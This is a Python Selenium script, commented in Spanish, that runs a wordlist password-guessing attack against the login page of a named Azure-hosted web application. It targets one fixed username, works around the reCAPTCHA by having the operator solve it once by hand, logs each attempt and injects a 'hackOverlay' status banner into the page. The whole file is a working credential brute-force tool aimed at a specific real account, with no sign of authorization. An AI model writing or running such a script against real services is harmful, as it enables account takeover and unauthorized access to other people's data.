import time
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from datetime import datetime

# --- Configuración del driver ---
options = webdriver.ChromeOptions()
driver = webdriver.Chrome(options=options)

driver.get("https://livelis-frontend-annar-demo.azurewebsites.net/#/login")

# --- Usuario fijo ---
usuario = "rafael.ruge"

# --- Archivo de wordlist ---
wordlist_file = "wordlist_extendido_leet_reporte.txt"

# --- Leer contraseñas desde el wordlist ---
with open(wordlist_file, "r", encoding="utf-8") as f:
    passwords = [line.strip() for line in f if line.strip()]

print(f"📂 Wordlist cargado: {len(passwords)} contraseñas desde {wordlist_file}")

# --- Archivo de resultados ---
log_file = "resultados.txt"

def registrar_resultado(texto):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with open(log_file, "a", encoding="utf-8") as f:
        f.write(f"[{timestamp}] {texto}\n")
    print(f"[{timestamp}] {texto}")

# --- Inyectar banner flotante en el navegador ---
driver.execute_script("""
if (!document.getElementById('hackOverlay')) {
    let div = document.createElement('div');
    div.id = 'hackOverlay';
    div.style.position = 'fixed';
    div.style.bottom = '10px';
    div.style.right = '10px';
    div.style.background = 'rgba(0,0,0,0.8)';
    div.style.color = 'lime';
    div.style.padding = '10px';
    div.style.borderRadius = '8px';
    div.style.fontFamily = 'monospace';
    div.style.zIndex = '99999';
    div.innerText = 'Esperando...';
    document.body.appendChild(div);
}
""")

def mostrar_en_overlay(texto):
    driver.execute_script(f"""
        document.getElementById('hackOverlay').innerText = `{texto}`;
    """)

# --- Esperar que resuelvas el reCAPTCHA ---
print("⚠️ Completa el reCAPTCHA manualmente en el navegador.")
input("✅ Cuando termines el captcha, presiona ENTER aquí para continuar...")

# --- Probar contraseñas del wordlist ---
for intento, pwd in enumerate(passwords, 1):
    try:
        msg = f"🔑 Intento {intento}/{len(passwords)} → {pwd}"
        registrar_resultado(msg)
        mostrar_en_overlay(msg)

        # Limpiar campos
        user_input = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.XPATH, "//input[@formcontrolname='user']"))
        )
        pass_input = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.XPATH, "//input[@formcontrolname='password']"))
        )

        user_input.clear()
        pass_input.clear()

        # Ingresar credenciales
        user_input.send_keys(usuario)
        pass_input.send_keys(pwd)

        # Click en botón INGRESAR
        boton_ingresar = WebDriverWait(driver, 10).until(
            EC.element_to_be_clickable((By.XPATH, "//button[normalize-space()='INGRESAR']"))
        )
        boton_ingresar.click()

        # Verificar resultado
        WebDriverWait(driver, 5).until(
            lambda d: d.find_elements(By.CLASS_NAME, "alert") or d.current_url != "https://livelis-frontend-annar-demo.azurewebsites.net/#/login"
        )

        errores = driver.find_elements(By.CLASS_NAME, "alert")
        if errores:
            mostrar_en_overlay(f"❌ Fallo con {pwd}")
            registrar_resultado(f"❌ Fallo con contraseña: {pwd}")
        elif driver.current_url != "https://livelis-frontend-annar-demo.azurewebsites.net/#/login":
            mostrar_en_overlay(f"✅ ¡Éxito con {pwd}!")
            registrar_resultado(f"✅ ¡Login exitoso con contraseña: {pwd}!")
            break
        else:
            mostrar_en_overlay("⚠️ Resultado incierto")
            registrar_resultado("⚠️ No se detectó mensaje claro, pero no hubo éxito.")
    except Exception as e:
        mostrar_en_overlay(f"⚠️ Error en intento {intento}")
        registrar_resultado(f"⚠️ Error en intento {intento}: {e}")

registrar_resultado("🏁 Pruebas finalizadas. El navegador quedará abierto.")
mostrar_en_overlay("🏁 Pruebas finalizadas.")